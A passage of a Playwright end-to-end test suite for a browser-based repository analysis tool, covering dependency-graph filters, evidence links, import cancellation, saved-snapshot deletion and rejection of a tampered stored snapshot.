    await expect(page.getByText(/unsupported.*TypeScript import assignment/)).toBeVisible()
    await expect(page.getByText(/syntax.*Syntax errors/)).toBeVisible()
    await page.getByRole('link', { name: 'See connections' }).click()
    await page.getByLabel('Node kind').selectOption('module')
    await page.getByLabel('Exact file path').fill('app.tsx')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: /app\.tsx.*app\.tsx/ }).click()
    const outgoing = page.getByRole('heading', { name: 'Outgoing relationships' }).locator('..')
    await expect(outgoing.getByRole('listitem')).toHaveCount(4)
    for (const [target, line] of [['ui/Panel.jsx', 1], ['boot.js', 2], ['lib/index.ts', 3], ['app.tsx.App', 12]] as const) {
      const edge = outgoing.getByRole('listitem').filter({ has: page.getByRole('button', { name: target, exact: true }) })
      await expect(edge.getByRole('link', { name: 'app.tsx:' + line })).toBeVisible()
    }
    await outgoing.getByRole('link', { name: 'app.tsx:12' }).click()
    await expect(page.getByRole('region', { name: 'Evidence inspector' })).toContainText('export const App = () => <Panel />;')
    await expect(page.getByRole('link', { name: 'GitHub', exact: true })).toHaveAttribute('href', 'https://github.com/example/mixed-project/blob/' + sha + '/app.tsx#L12')
    await page.getByRole('link', { name: 'Dependency graph', exact: true }).click()
    await page.getByLabel('Node kind').selectOption('method')
    await page.getByLabel('Exact file path').fill('lib/index.ts')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: /Library\.run.*lib\/index\.ts/ }).click()
    const inspector = page.getByRole('region', { name: 'Selected node inspector' })
    await expect(inspector).toContainText('lib/index.ts:2')
    await expect(inspector).toContainText('async')
    await inspector.getByRole('button', { name: 'Inspect source' }).click()
    await expect(page.getByRole('link', { name: 'GitHub', exact: true }).last()).toHaveAttribute('href', 'https://github.com/example/mixed-project/blob/' + sha + '/lib/index.ts#L2')
    for (const [path, name] of [['boot.js', 'boot.js.boot'], ['ui/Panel.jsx', 'ui/Panel.jsx.Panel']]) {
      await page.getByLabel('Node kind').selectOption('function')
      await page.getByLabel('Exact file path').fill(path)
      await page.getByRole('button', { name: 'Apply filters' }).click()
      await page.getByRole('button', { name: name + ' ' + path, exact: true }).click()
      await expect(inspector).toContainText(path + ':1')
      await expect(inspector.getByRole('link', { name: 'Open file' })).toHaveAttribute('href', new RegExp('line=1$'))
    }
    await page.getByRole('link', { name: 'Code search', exact: true }).click()
    await page.getByLabel('Search query').fill('keep_python')
    await page.getByRole('button', { name: 'Search', exact: true }).click()
    await expect(page.getByRole('region', { name: 'Search results' })).toContainText('python.py')
    expect(await page.evaluate(() => document.documentElement.scrollWidth)).toBeLessThanOrEqual(390)
  })

  test('cancels while loading the TSX grammar without saving a partial graph', async ({ page }) => {
    await page.route(/tree-sitter-tsx.*\.wasm/, () => undefined)
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByText('Analysing definitions and imports')).toBeVisible()
    await page.getByRole('button', { name: 'Cancel import' }).click()
    await expect(page.getByRole('button', { name: 'Import and analyse' })).toBeEnabled()
    await page.reload()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
  })

  test('opens Java import evidence and restores a mixed snapshot at mobile width', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'See connections' }).click()
    await page.getByLabel('Node kind').selectOption('module')
    await page.getByLabel('Exact file path').fill('java/Main.java')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: 'app.Main.java java/Main.java', exact: true }).click()
    const outgoing = page.getByRole('heading', { name: 'Outgoing relationships' }).locator('..')
    const importEdge = outgoing.getByRole('listitem').filter({ has: page.getByRole('button', { name: 'lib.Helper.java', exact: true }) })
    await importEdge.getByRole('link', { name: 'java/Main.java:2' }).click()
    const evidence = page.getByRole('region', { name: 'Evidence inspector' })
    await expect(evidence).toContainText('import lib.Helper;')
    const link = 'https://github.com/example/mixed-project/blob/' + sha + '/java/Main.java#L2-L6'
    await expect(evidence.getByRole('link', { name: 'GitHub' })).toHaveAttribute('href', link)
    await page.reload()
    await expect(evidence.getByRole('link', { name: 'GitHub' })).toHaveAttribute('href', link)
    await page.getByRole('link', { name: 'Code search', exact: true }).click()
    await page.getByLabel('Search query').fill('VALUE')
    await page.getByRole('button', { name: 'Search', exact: true }).click()
    await expect(page.getByRole('region', { name: 'Search results' })).toContainText('java/Main.java')
  })

  test('cancels Java parsing before publishing any part of a mixed snapshot', async ({ page }) => {
    let requested: () => void = () => {}
    const loading = new Promise<void>(resolve => { requested = resolve })
    await page.route('**/tree-sitter-java-*.wasm', () => { requested() })
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await loading
    await page.getByRole('button', { name: 'Cancel import' }).click()
    await expect(page.getByRole('button', { name: 'Import and analyse' })).toBeEnabled()
    await page.reload()
    await expect(page.getByRole('link', { name: /example\/mixed-project/ })).toHaveCount(0)
  })

  test('explores a quoted C include and C++ namespace after refresh, then deletes the saved import', async ({ page }) => {
    await page.setViewportSize({ width: 390, height: 844 })
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await page.getByRole('link', { name: 'See connections' }).click()
    await page.getByLabel('Node kind').selectOption('module')
    await page.getByLabel('Exact file path').fill('native/main.c')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: 'native/main.c native/main.c', exact: true }).click()
    const outgoing = page.getByRole('heading', { name: 'Outgoing relationships' }).locator('..')
    const include = outgoing.getByRole('listitem').filter({ has: page.getByRole('button', { name: 'native/local.h', exact: true }) })
    await include.getByRole('link', { name: 'native/main.c:2' }).click()
    const evidence = page.getByRole('region', { name: 'Evidence inspector' })
    const permalink = 'https://github.com/example/mixed-project/blob/' + sha + '/native/main.c#L2-L3'
    await expect(evidence).toContainText('#include "local.h"')
    await expect(evidence.getByRole('link', { name: 'GitHub' })).toHaveAttribute('href', permalink)
    await page.reload()
    await expect(evidence.getByRole('link', { name: 'GitHub' })).toHaveAttribute('href', permalink)
    await page.getByRole('link', { name: 'Dependency graph', exact: true }).click()
    await expect(page.getByRole('heading', { name: 'Dependency graph', exact: true })).toBeVisible()
    await page.getByLabel('Node kind').selectOption('module')
    await page.getByLabel('Exact file path').fill('native/scope.cpp')
    await page.getByRole('button', { name: 'Apply filters' }).click()
    await page.getByRole('button', { name: 'native/scope.cpp native/scope.cpp', exact: true }).click()
    await outgoing.getByRole('button', { name: 'sample', exact: true }).click()
    await expect(outgoing.getByRole('button', { name: 'sample::Box', exact: true })).toBeVisible()
    await page.getByRole('link', { name: 'Back to landing page' }).click()
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    page.once('dialog', dialog => dialog.accept())
    await page.getByRole('button', { name: 'Delete example/mixed-project' }).click()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
    await page.reload()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
  })

  test('cancels C/C++ analysis before the mixed snapshot is published', async ({ page }) => {
    let requested: () => void = () => {}
    const loading = new Promise<void>(resolve => { requested = resolve })
    await page.route('**/tree-sitter-cpp-*.wasm', () => { requested() })
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await loading
    await page.getByRole('button', { name: 'Cancel import' }).click()
    await expect(page.getByRole('button', { name: 'Import and analyse' })).toBeEnabled()
    await page.reload()
    await expect(page.getByText('No saved imports yet.')).toBeVisible()
  })

  test('rejects a saved C include whose target was changed to a different language', async ({ page }) => {
    await page.getByRole('button', { name: 'Import and analyse' }).click()
    await expect(page.getByRole('link', { name: 'See connections' })).toBeVisible()
    await page.getByRole('link', { name: 'Back to landing page' }).click()
    await page.getByRole('link', { name: 'Import a GitHub repository' }).click()
    await page.evaluate(async () => {
      await new Promise<void>((resolve, reject) => {
        const request = indexedDB.open('repobrain-browser')
        request.onerror = () => reject(request.error)
        request.onsuccess = () => {
          const db = request.result
          const transaction = db.transaction('snapshots', 'readwrite')
          const cursor = transaction.objectStore('snapshots').openCursor()
          cursor.onsuccess = () => {
            if (!cursor.result) { transaction.abort(); return }
            const saved = cursor.result.value
            const main = saved.analysis.nodes.find((node: { path: string }) => node.path === 'native/main.c')
            const python = saved.analysis.nodes.find((node: { path: string }) => node.path === 'python.py')
            const include = saved.analysis.edges.find((edge: { source_id: string; relationship: string }) =>
              edge.source_id === main.id && edge.relationship === 'IMPORTS')
            include.target_id = python.id
            cursor.result.update(saved)
          }
          transaction.oncomplete = () => { db.close(); resolve() }
          transaction.onabort = () => { db.close(); reject(transaction.error) }
        }
      })
    })
    await page.reload()
    await expect(page.getByText(/Some stored snapshots could not be reopened/)).toBeVisible()
    await expect(page.getByRole('button', { name: 'Delete example/mixed-project' })).toHaveCount(0)
  })
})
